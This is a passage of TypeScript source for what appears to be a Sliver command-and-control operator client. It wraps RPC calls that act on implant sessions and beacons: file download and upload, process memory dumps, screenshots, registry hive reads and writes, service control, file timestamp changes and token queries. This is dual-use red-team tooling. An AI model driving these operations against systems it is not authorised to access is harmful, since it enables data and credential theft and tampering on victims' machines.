  private readonly managedSocks5Proxies = new Set<ManagedSocks5Proxy>();
  private readonly socksTunnelLeases = new SocksTunnelLeases();
  private readonly managedReversePortForwards = new Map<string, ManagedReversePortForward>();
  private readonly hostMetricsOperations = new Set<HostMetricsOperation>();
  private readonly builderOperations = new Set<RpcStreamOperation>();

  private readonly eventSubject = new Subject<Event>();
  readonly event$ = this.eventSubject.asObservable();
  private readonly eventStreamStateSubject = new BehaviorSubject<SliverEventStreamState>({
    status: "stopped",
    attempt: 0,
  });
  readonly eventStreamState$ = this.eventStreamStateSubject.asObservable();

  readonly session$ = this.event$.pipe(filter((event): event is Event & { Session: NonNullable<Event["Session"]> } =>
    event.Session !== undefined
  ));
  readonly job$ = this.event$.pipe(filter((event): event is Event & { Job: NonNullable<Event["Job"]> } =>
    event.Job !== undefined
  ));
  readonly client$ = this.event$.pipe(filter((event): event is Event & { Client: NonNullable<Event["Client"]> } =>
    event.Client !== undefined
  ));

  /** Live chat events, including ephemeral read-state updates. Recover missed events with chatGetHistory(). */
  readonly chat$ = this.event$.pipe(
    filter((event): event is Event & { Chat: ChatEvent } =>
      event.EventType === SliverClient.EVENT_CHAT && event.Chat !== undefined),
    map((event) => event.Chat),
  );

  readonly beacon$ = this.event$.pipe(filter((event) => event.EventType === SliverClient.EVENT_BEACON_REGISTERED));
  readonly taskResult$ = this.event$.pipe(filter((event) => event.EventType === SliverClient.EVENT_BEACON_TASKRESULT));

  constructor(readonly config: SliverClientConfig) {
    if (Object.prototype.hasOwnProperty.call(config, "wg")) {
      throw new Error(
        "WireGuard operator transport is not supported; use a direct mTLS operator config",
      );
    }
  }

  rpcHost(): string {
    return `${this.config.lhost}:${this.config.lport}`;
  }

  private clientFor(domain: RpcMessageDomain): SliverRPCClient {
    const client = this.rpcClients[domain];
    if (!client) throw new Error("SliverClient is not connected");
    return client;
  }

  get rpc(): SliverRPCClient {
    return this.clientFor("control");
  }

  private get inventoryRpc(): SliverRPCClient {
    return this.clientFor("inventory");
  }

  private get artifactRpc(): SliverRPCClient {
    return this.clientFor("artifact");
  }

  private get buildArtifactRpc(): SliverRPCClient {
    return this.clientFor("build-artifact");
  }

  private get workbenchArtifactRpc(): SliverRPCClient {
    return this.clientFor("workbench-artifact");
  }

  private get taskContentRpc(): SliverRPCClient {
    return this.clientFor("task-content");
  }

  private sessionRequest(sessionId: string, timeoutSeconds: OperationTimeout): CommonRequest {
    return {
      Async: false,
      Timeout: timeoutSecondsToNanoseconds(timeoutSeconds),
      BeaconID: "",
      SessionID: sessionId,
    };
  }

  private beaconRequest(beaconId: string, timeoutSeconds: OperationTimeout): CommonRequest {
    return {
      Async: true,
      Timeout: timeoutSecondsToNanoseconds(timeoutSeconds),
      BeaconID: beaconId,
      SessionID: "",
    };
  }

  private m4SessionRequest(sessionId: string, timeoutSeconds: OperationTimeout): CommonRequest {
    assertNonEmptyString(sessionId, "Session id");
    return this.sessionRequest(sessionId, timeoutSeconds);
  }

  private m4BeaconRequest(beaconId: string, timeoutSeconds: OperationTimeout): CommonRequest {
    assertNonEmptyString(beaconId, "Beacon id");
    return this.beaconRequest(beaconId, timeoutSeconds);
  }

  get isConnected(): boolean {
    return this.rpcClients.control !== undefined;
  }

  private enqueueLifecycle<T>(operation: () => Promise<T>): Promise<T> {
    const result = this.lifecycleTail.then(operation, operation);
    this.lifecycleTail = result.then(() => undefined, () => undefined);
    return result;
  }

  connect(options: OperationTimeout = DEFAULT_TIMEOUT_SECONDS): Promise<this> {
    let finishHandoff!: () => void;
    const handoff = new Promise<void>((resolve) => { finishHandoff = resolve; });
    const result = withTimeoutSignal(options, (signal) => {
      let owner: AbortController | undefined;
      const connecting = this.enqueueLifecycle(() => this.connectUnlocked({
        timeoutSeconds: operationTimeoutSeconds(options), signal,
      }, (connection) => { owner = connection; }));
      // Reserve cleanup before another lifecycle operation can adopt these
      // channels. Cancellation can still win while the connection's result is
      // being handed back through the promise chain.
      void this.enqueueLifecycle(async () => {
        await handoff;
        if (signal.aborted && owner && this.eventsAbort === owner) await this.disconnectUnlocked();
      }).catch(() => undefined);
      return connecting;
    });
    return result.finally(finishHandoff);
  }

  private async connectUnlocked(options: OperationTimeout, onCreated: (owner: AbortController) => void): Promise<this> {
    operationOptions(options).signal?.throwIfAborted();
    if (this.rpcClients.control) return this;

    this.eventsAbort = new AbortController();
    onCreated(this.eventsAbort);
    this.tunnels = new TunnelManager();
    this.tunnelStateSubscription = this.tunnels.transportState$.subscribe((state) => {
      this.tunnelStreamStateSubject.next(state);
    });

    try {
      const credentials = createSliverRpcCredentials(this.config);
      for (const domain of RPC_MESSAGE_DOMAINS) {
        const authorityOverride = rpcTlsAuthorityOverride(this.config.lhost);
        const channel = createChannel(
          this.rpcHost(),
          credentials,
          rpcMessageChannelOptions(domain, authorityOverride),
        );
        this.channels[domain] = channel;
        this.rpcClients[domain] = createClient(SliverRPCDefinition, channel);
      }

      // Ensure auth and connectivity are working before we start streams.
      await this.getVersion(options);

      this.tunnels.start(this.clientFor("tunnel-stream"));
      this.startEventsStream();
      await this.reconcileManagedReversePortForwards(operationOptions(options));
      operationOptions(options).signal?.throwIfAborted();
      return this;
    } catch (error) {
      await this.disconnectUnlocked();
      throw error;
    }
  }

  disconnect(): Promise<void> {
    return this.enqueueLifecycle(() => this.disconnectUnlocked());
  }

  private async disconnectUnlocked(): Promise<void> {
    this.eventsAbort?.abort();
    this.eventsAbort = null;

    for (const operation of this.hostMetricsOperations) operation.abort();
    for (const operation of this.builderOperations) operation.abort();

    for (const forward of this.managedReversePortForwards.values()) {
      forward.markDetached("client-disconnected");
    }
    await Promise.allSettled([
      ...[...this.managedPortForwards].map((forward) => forward.closeForClientDisconnect()),
      ...[...this.managedSocks5Proxies].map((proxy) => proxy.close("client-disconnected")),
    ]);

    await this.tunnels?.stop();
    this.tunnels = null;
    this.tunnelStateSubscription?.unsubscribe();
    this.tunnelStateSubscription = undefined;

    for (const domain of RPC_MESSAGE_DOMAINS) {
      delete this.rpcClients[domain];
      this.channels[domain]?.close();
      delete this.channels[domain];
    }

    this.eventStreamStateSubject.next({ status: "stopped", attempt: 0 });
  }

  private startEventsStream(): void {
    const rpc = this.rpcClients.control;
    const abort = this.eventsAbort;
    if (!rpc || !abort) return;

    (async () => {
      let attempt = 0;

      while (!abort.signal.aborted && this.rpcClients.control === rpc) {
        this.eventStreamStateSubject.next({
          status: attempt === 0 ? "connecting" : "retrying",
          attempt,
        });

        try {
          const stream = rpc.events(this.empty, { signal: abort.signal });
          let established = false;

          for await (const event of stream) {
            if (!established) {
              established = true;
              this.eventStreamStateSubject.next({ status: "connected", attempt });
              attempt = 0;
            }
            this.eventSubject.next(event);
          }

          if (!abort.signal.aborted) {
            throw new Error("Sliver event stream ended unexpectedly");
          }
        } catch (err) {
          // Abort is expected on disconnect; don't surface it as a retry.
          if (abort.signal.aborted || this.rpcClients.control !== rpc) {
            return;
          }

          attempt += 1;
          this.eventStreamStateSubject.next({
            status: "retrying",
            attempt,
            error: errorMessage(err),
          });

          const delayMs = Math.min(EVENT_RETRY_INITIAL_MS * (2 ** (attempt - 1)), EVENT_RETRY_MAX_MS);
          await abortableDelay(delayMs, abort.signal);
        }
      }
    })();
  }

  // --- Convenience APIs (typed, promise-based) ---

  getVersion(timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS): Promise<Version> {
    return withTimeoutSignal(timeoutSeconds, (signal) => this.rpc.getVersion(this.empty, { signal }));
  }

  getOperators(timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS): Promise<Operators> {
    return withTimeoutSignal(timeoutSeconds, (signal) => this.rpc.getOperators(this.empty, { signal }));
  }

  getSessions(timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS): Promise<Sessions> {
    return withTimeoutSignal(timeoutSeconds, (signal) => this.inventoryRpc.getSessions(this.empty, { signal }));
  }

  /** Publish the session this operator is using; an empty id clears that selection. */
  setActiveSession(sessionId = "", timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS): Promise<Empty> {
    if (typeof sessionId !== "string" || (sessionId !== "" && !sessionId.trim())) {
      throw new Error("Session id must be non-empty or an empty string to clear the active session");
    }
    return withTimeoutSignal(timeoutSeconds, (signal) => this.rpc.setActiveSession({ SessionID: sessionId }, { signal }));
  }

  getHostMetrics(options: HostMetricsQueryOptions = {}, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS): Promise<HostMetricsUpdate> {
    const query = hostMetricsQuery(options);
    return withTimeoutSignal(timeoutSeconds, (signal) => this.inventoryRpc.getHostMetrics(query, { signal }));
  }

  /** Initial snapshot followed by deltas. Breaking iteration cancels the stream. */
  watchHostMetrics(
    options: HostMetricsQueryOptions = {},
    operation: HostMetricsStreamOptions = {},
  ): AsyncIterable<HostMetricsUpdate> {
    const query = hostMetricsQuery(options);
    validateTimeoutSeconds(operation.timeoutSeconds ?? 0);
    const client = this;
    return {
      [Symbol.asyncIterator]() {
        const rpc = client.inventoryRpc;
        const scope = client.createHostMetricsOperation(operation);
        try {
          scope.signal.throwIfAborted();
          return hostMetricsIterator(rpc.watchHostMetrics(query, { signal: scope.signal }), scope);
        } catch (error) {
          scope.dispose();
          throw error;
        }
      },
    };
  }

  /** Report for a live builder/crackstation registration negotiated with metrics v1. */
  async reportHostMetrics(
    registrationId: string,
    readings: AsyncIterable<HostMetricsReading>,
    operation: HostMetricsStreamOptions = {},
  ): Promise<Empty> {
    assertNonEmptyString(registrationId, "Host metrics registration id");
    const rpc = this.rpc;
    const scope = this.createHostMetricsOperation(operation);
    try {
      scope.signal.throwIfAborted();
      return await rpc.reportHostMetrics(hostMetricsReadings(readings, scope.signal), {
        signal: scope.signal,
        metadata: Metadata({ [HOST_METRICS_REGISTRATION_HEADER]: registrationId }),
      });
    } finally {
      scope.abort();
    }
  }

  private createHostMetricsOperation(options: HostMetricsStreamOptions): HostMetricsOperation {
    const scope = new HostMetricsOperation(options, (completed) => this.hostMetricsOperations.delete(completed));
    if (!scope.signal.aborted) this.hostMetricsOperations.add(scope);
    return scope;
  }

  getBeacons(timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS): Promise<Beacons> {
    return withTimeoutSignal(timeoutSeconds, (signal) => this.inventoryRpc.getBeacons(this.empty, { signal }));
  }

  renameSession(sessionId: string, name: string, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS): Promise<Empty> {
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.rpc.rename({ SessionID: sessionId, BeaconID: "", Name: name }, { signal }),
    );
  }

  renameBeacon(beaconId: string, name: string, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS): Promise<Empty> {
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.rpc.rename({ SessionID: "", BeaconID: beaconId, Name: name }, { signal }),
    );
  }

  pingSession(sessionId: string, nonce: number, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS): Promise<Ping> {
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.rpc.ping(
        { Nonce: nonce, Request: this.sessionRequest(sessionId, timeoutSeconds) },
        { signal },
      ),
    );
  }

  pingBeacon(beaconId: string, nonce: number, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS): Promise<Ping> {
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.rpc.ping(
        { Nonce: nonce, Request: this.beaconRequest(beaconId, timeoutSeconds) },
        { signal },
      ),
    );
  }

  getEnvSession(sessionId: string, name = "", timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS): Promise<EnvInfo> {
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.rpc.getEnv(
        { Name: name, Request: this.sessionRequest(sessionId, timeoutSeconds) },
        { signal },
      ),
    );
  }

  getEnvBeacon(beaconId: string, name = "", timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS): Promise<EnvInfo> {
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.rpc.getEnv(
        { Name: name, Request: this.beaconRequest(beaconId, timeoutSeconds) },
        { signal },
      ),
    );
  }

  setEnvSession(
    sessionId: string,
    key: string,
    value: string,
    timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS,
  ): Promise<SetEnv> {
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.rpc.setEnv(
        {
          Variable: { Key: key, Value: value },
          Request: this.sessionRequest(sessionId, timeoutSeconds),
        },
        { signal },
      ),
    );
  }

  setEnvBeacon(
    beaconId: string,
    key: string,
    value: string,
    timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS,
  ): Promise<SetEnv> {
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.rpc.setEnv(
        {
          Variable: { Key: key, Value: value },
          Request: this.beaconRequest(beaconId, timeoutSeconds),
        },
        { signal },
      ),
    );
  }

  unsetEnvSession(sessionId: string, name: string, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS): Promise<UnsetEnv> {
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.rpc.unsetEnv(
        { Name: name, Request: this.sessionRequest(sessionId, timeoutSeconds) },
        { signal },
      ),
    );
  }

  unsetEnvBeacon(beaconId: string, name: string, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS): Promise<UnsetEnv> {
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.rpc.unsetEnv(
        { Name: name, Request: this.beaconRequest(beaconId, timeoutSeconds) },
        { signal },
      ),
    );
  }

  // --- Explicit M2 session workbench APIs ---

  currentTokenOwnerSession(sessionId: string, timeoutSeconds: OperationTimeout = M4_DEFAULT_TIMEOUT_SECONDS) {
    timeoutSeconds = operationOptions(timeoutSeconds, M4_DEFAULT_TIMEOUT_SECONDS);
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.rpc.currentTokenOwner(
        { Request: this.m4SessionRequest(sessionId, timeoutSeconds) },
        { signal },
      ),
    );
  }

  currentTokenOwnerBeacon(beaconId: string, timeoutSeconds: OperationTimeout = M4_DEFAULT_TIMEOUT_SECONDS) {
    timeoutSeconds = operationOptions(timeoutSeconds, M4_DEFAULT_TIMEOUT_SECONDS);
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.rpc.currentTokenOwner(
        { Request: this.m4BeaconRequest(beaconId, timeoutSeconds) },
        { signal },
      ),
    );
  }

  listEnvSession(sessionId: string, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS): Promise<EnvInfo> {
    return this.getEnvSession(sessionId, "", timeoutSeconds);
  }

  revealEnvSession(sessionId: string, exactName: string, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS): Promise<EnvInfo> {
    assertNonEmptyString(exactName, "Environment variable name");
    return this.getEnvSession(sessionId, exactName, timeoutSeconds);
  }

  ifconfigSession(sessionId: string, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.rpc.ifconfig(
        { Request: this.sessionRequest(sessionId, timeoutSeconds) },
        { signal },
      ),
    );
  }

  netstatSession(
    sessionId: string,
    options: SessionNetstatOptions,
    timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS,
  ) {
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.rpc.netstat(
        {
          TCP: options.tcp,
          UDP: options.udp,
          IP4: options.ip4,
          IP6: options.ip6,
          Listening: options.listening,
          Request: this.sessionRequest(sessionId, timeoutSeconds),
        },
        { signal },
      ),
    );
  }

  pwdSession(sessionId: string, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.rpc.pwd(
        { Request: this.sessionRequest(sessionId, timeoutSeconds) },
        { signal },
      ),
    );
  }

  cdSession(sessionId: string, path: string, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.rpc.cd(
        { Path: path, Request: this.sessionRequest(sessionId, timeoutSeconds) },
        { signal },
      ),
    );
  }

  lsSession(sessionId: string, path = ".", timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.rpc.ls(
        { Path: path, Request: this.sessionRequest(sessionId, timeoutSeconds) },
        { signal },
      ),
    );
  }

  downloadFileSession(
    sessionId: string,
    path: string,
    options: SessionDownloadFileOptions = {},
    timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS,
  ) {
    const maxBytes = boundedArtifactByteCount(options.maxBytes);
    const start = boundedNonNegativeInteger(options.start ?? 0, "Download start");
    const stop = boundedNonNegativeInteger(options.stop ?? 0, "Download stop");
    const maxLines = boundedNonNegativeInteger(options.maxLines ?? 0, "Download max lines");
    const fromEnd = options.fromEnd ?? false;
    if (typeof fromEnd !== "boolean") throw new Error("Download from-end must be a boolean");
    if (fromEnd && (start !== 0 || stop !== 0 || maxLines !== 0)) {
      throw new Error("Download from-end cannot be combined with start, stop, or max lines");
    }
    return withTimeoutSignal(timeoutSeconds, async (signal) => {
      const response = await this.workbenchArtifactRpc.download(
        {
          Path: path,
          Start: String(start),
          Stop: String(stop),
          Recurse: false,
          MaxBytes: String(fromEnd ? -maxBytes : maxBytes),
          MaxLines: String(maxLines),
          RestrictedToFile: true,
          Request: this.sessionRequest(sessionId, timeoutSeconds),
        },
        { signal },
      );
      try {
        assertImplantResponse(response.Response?.Err, "Download");
        if (!response.Exists || response.IsDir) {
          throw new Error("Download is unavailable or is not a single file");
        }
        const data = await decodeBoundedArtifact(response.Data, response.Encoder, maxBytes, "Download");
        return { ...response, Encoder: "", Data: data };
      } catch (error) {
        response.Data.fill(0);
        throw error;
      }
    });
  }

  uploadSession(
    sessionId: string,
    path: string,
    data: Buffer,
    options: SessionUploadOptions = {},
    timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS,
  ) {
    assertBoundedArtifact(data, "Upload");
    const ownedData = Buffer.from(data);
    return withTimeoutSignal(timeoutSeconds, async (signal) => {
      let payload: Buffer;
      try {
        payload = await gzip(ownedData);
      } finally {
        ownedData.fill(0);
      }
      try {
        const response = await this.workbenchArtifactRpc.upload(
          {
            Path: path,
            Encoder: "gzip",
            Data: payload,
            IsIOC: options.isIOC ?? false,
            FileName: options.fileName ?? "",
            IsDirectory: options.isDirectory ?? false,
            Overwrite: options.overwrite ?? false,
            Request: this.sessionRequest(sessionId, timeoutSeconds),
          },
          { signal },
        );
        return response;
      } finally {
        payload.fill(0);
      }
    }).finally(() => ownedData.fill(0));
  }

  grepSession(
    sessionId: string,
    path: string,
    searchPattern: string,
    options: SessionGrepOptions = {},
    timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS,
  ) {
    const linesBefore = boundedNonNegativeInt32(options.linesBefore ?? 0, "Grep lines before");
    const linesAfter = boundedNonNegativeInt32(options.linesAfter ?? 0, "Grep lines after");
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.rpc.grep(
        {
          SearchPattern: searchPattern,
          Path: path,
          Recursive: options.recursive ?? false,
          LinesBefore: linesBefore,
          LinesAfter: linesAfter,
          Request: this.sessionRequest(sessionId, timeoutSeconds),
        },
        { signal },
      ),
    );
  }

  cpSession(sessionId: string, source: string, destination: string, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.rpc.cp(
        { Src: source, Dst: destination, Request: this.sessionRequest(sessionId, timeoutSeconds) },
        { signal },
      ),
    );
  }

  mvSession(sessionId: string, source: string, destination: string, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.rpc.mv(
        { Src: source, Dst: destination, Request: this.sessionRequest(sessionId, timeoutSeconds) },
        { signal },
      ),
    );
  }

  mkdirSession(sessionId: string, path: string, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.rpc.mkdir(
        { Path: path, Request: this.sessionRequest(sessionId, timeoutSeconds) },
        { signal },
      ),
    );
  }

  rmSession(
    sessionId: string,
    path: string,
    recursive = false,
    force = false,
    timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS,
  ) {
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.rpc.rm(
        { Path: path, Recursive: recursive, Force: force, Request: this.sessionRequest(sessionId, timeoutSeconds) },
        { signal },
      ),
    );
  }

  mountsSession(sessionId: string, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.rpc.mount(
        { Request: this.sessionRequest(sessionId, timeoutSeconds) },
        { signal },
      ),
    );
  }

  memfilesListSession(sessionId: string, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.rpc.memfilesList(
        { Request: this.sessionRequest(sessionId, timeoutSeconds) },
        { signal },
      ),
    );
  }

  memfilesAddSession(sessionId: string, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.rpc.memfilesAdd(
        { Request: this.sessionRequest(sessionId, timeoutSeconds) },
        { signal },
      ),
    );
  }

  memfilesRmSession(sessionId: string, fd: string, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.rpc.memfilesRm(
        { Fd: fd, Request: this.sessionRequest(sessionId, timeoutSeconds) },
        { signal },
      ),
    );
  }

  chmodSession(
    sessionId: string,
    path: string,
    fileMode: string,
    recursive = false,
    timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS,
  ) {
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.rpc.chmod(
        { Path: path, FileMode: fileMode, Recursive: recursive, Request: this.sessionRequest(sessionId, timeoutSeconds) },
        { signal },
      ),
    );
  }

  chownSession(
    sessionId: string,
    path: string,
    uid: string,
    gid: string,
    recursive = false,
    timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS,
  ) {
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.rpc.chown(
        { Path: path, Uid: uid, Gid: gid, Recursive: recursive, Request: this.sessionRequest(sessionId, timeoutSeconds) },
        { signal },
      ),
    );
  }

  chtimesSession(
    sessionId: string,
    path: string,
    accessTime: string,
    modificationTime: string,
    timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS,
  ) {
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.rpc.chtimes(
        { Path: path, ATime: accessTime, MTime: modificationTime, Request: this.sessionRequest(sessionId, timeoutSeconds) },
        { signal },
      ),
    );
  }

  psSession(sessionId: string, fullInfo = false, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.rpc.ps(
        { FullInfo: fullInfo, Request: this.sessionRequest(sessionId, timeoutSeconds) },
        { signal },
      ),
    );
  }

  terminateSessionProcess(
    sessionId: string,
    pid: number,
    force = false,
    timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS,
  ) {
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.rpc.terminate(
        { Pid: pid, Force: force, Request: this.sessionRequest(sessionId, timeoutSeconds) },
        { signal },
      ),
    );
  }

  processDumpSession(
    sessionId: string,
    pid: number,
    dumpTimeoutSeconds = 60,
    timeoutSeconds: OperationTimeout = dumpTimeoutSeconds + DEFAULT_TIMEOUT_SECONDS,
  ) {
    const validatedDumpTimeout = boundedPositiveInt32(dumpTimeoutSeconds, "Process dump timeout");
    timeoutSeconds = operationOptions(timeoutSeconds, validatedDumpTimeout + DEFAULT_TIMEOUT_SECONDS);
    return withTimeoutSignal(timeoutSeconds, async (signal) => {
      const response = await this.workbenchArtifactRpc.processDump(
        {
          Pid: pid,
          Timeout: validatedDumpTimeout,
          Request: this.sessionRequest(sessionId, timeoutSeconds),
        },
        { signal },
      );
      try {
        assertImplantResponse(response.Response?.Err, "Process dump");
        assertBoundedArtifact(response.Data, "Process dump");
        return response;
      } catch (error) {
        response.Data.fill(0);
        throw error;
      }
    });
  }

  screenshotSession(sessionId: string, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    return withTimeoutSignal(timeoutSeconds, async (signal) => {
      const response = await this.workbenchArtifactRpc.screenshot(
        { Request: this.sessionRequest(sessionId, timeoutSeconds) },
        { signal },
      );
      try {
        assertImplantResponse(response.Response?.Err, "Screenshot");
        assertBoundedArtifact(response.Data, "Screenshot");
        return response;
      } catch (error) {
        response.Data.fill(0);
        throw error;
      }
    });
  }

  servicesSession(sessionId: string, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.rpc.services(
        { Hostname: "", Request: this.sessionRequest(sessionId, timeoutSeconds) },
        { signal },
      ),
    );
  }

  serviceDetailSession(sessionId: string, serviceName: string, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.rpc.serviceDetail(
        {
          ServiceInfo: { ServiceName: serviceName, Hostname: "" },
          Request: this.sessionRequest(sessionId, timeoutSeconds),
        },
        { signal },
      ),
    );
  }

  startServiceSession(sessionId: string, serviceName: string, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.rpc.startServiceByName(
        {
          ServiceInfo: { ServiceName: serviceName, Hostname: "" },
          Request: this.sessionRequest(sessionId, timeoutSeconds),
        },
        { signal },
      ),
    );
  }

  stopServiceSession(sessionId: string, serviceName: string, timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS) {
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.rpc.stopService(
        {
          ServiceInfo: { ServiceName: serviceName, Hostname: "" },
          Request: this.sessionRequest(sessionId, timeoutSeconds),
        },
        { signal },
      ),
    );
  }

  registryReadSession(
    sessionId: string,
    hive: string,
    path: string,
    key: string,
    timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS,
  ) {
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.rpc.registryRead(
        { Hive: hive, Path: path, Key: key, Hostname: "", Request: this.sessionRequest(sessionId, timeoutSeconds) },
        { signal },
      ),
    );
  }

  registryListSubkeysSession(
    sessionId: string,
    hive: string,
    path: string,
    timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS,
  ) {
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.rpc.registryListSubKeys(
        { Hive: hive, Path: path, Hostname: "", Request: this.sessionRequest(sessionId, timeoutSeconds) },
        { signal },
      ),
    );
  }

  registryListValuesSession(
    sessionId: string,
    hive: string,
    path: string,
    timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS,
  ) {
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.rpc.registryListValues(
        { Hive: hive, Path: path, Hostname: "", Request: this.sessionRequest(sessionId, timeoutSeconds) },
        { signal },
      ),
    );
  }

  registryReadHiveSession(
    sessionId: string,
    rootHive: string,
    requestedHive: string,
    maxBytes = WORKBENCH_ARTIFACT_MAX_PAYLOAD_BYTES,
    timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS,
  ) {
    const boundedMaxBytes = boundedArtifactByteCount(maxBytes);
    return withTimeoutSignal(timeoutSeconds, async (signal) => {
      const response = await this.workbenchArtifactRpc.registryReadHive(
        { RootHive: rootHive, RequestedHive: requestedHive, Request: this.sessionRequest(sessionId, timeoutSeconds) },
        { signal },
      );
      try {
        assertImplantResponse(response.Response?.Err, "Registry hive read");
        const data = await decodeBoundedArtifact(response.Data, response.Encoder, boundedMaxBytes, "Registry hive read");
        return { ...response, Encoder: "", Data: data };
      } catch (error) {
        response.Data.fill(0);
        throw error;
      }
    });
  }

  registryWriteSession(
    sessionId: string,
    hive: string,
    path: string,
    key: string,
    value: SessionRegistryWriteValue,
    timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS,
  ) {
    const fields = registryWriteFields(value);
    const dispose = () => fields.ByteValue.fill(0);
    return withTimeoutSignal(timeoutSeconds, async (signal) => {
      try {
        return await this.rpc.registryWrite(
          {
            Hive: hive,
            Path: path,
            Key: key,
            Hostname: "",
            ...fields,
            Request: this.sessionRequest(sessionId, timeoutSeconds),
          },
          { signal },
        );
      } finally {
        dispose();
      }
    }).finally(dispose);
  }

  registryCreateKeySession(
    sessionId: string,
    hive: string,
    path: string,
    key: string,
    timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS,
  ) {
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.rpc.registryCreateKey(
        { Hive: hive, Path: path, Key: key, Hostname: "", Request: this.sessionRequest(sessionId, timeoutSeconds) },
        { signal },
      ),
    );
  }

  registryDeleteKeySession(
    sessionId: string,
    hive: string,
    path: string,
    key: string,
    timeoutSeconds: OperationTimeout = DEFAULT_TIMEOUT_SECONDS,
  ) {
    return withTimeoutSignal(timeoutSeconds, (signal) =>
      this.rpc.registryDeleteKey(
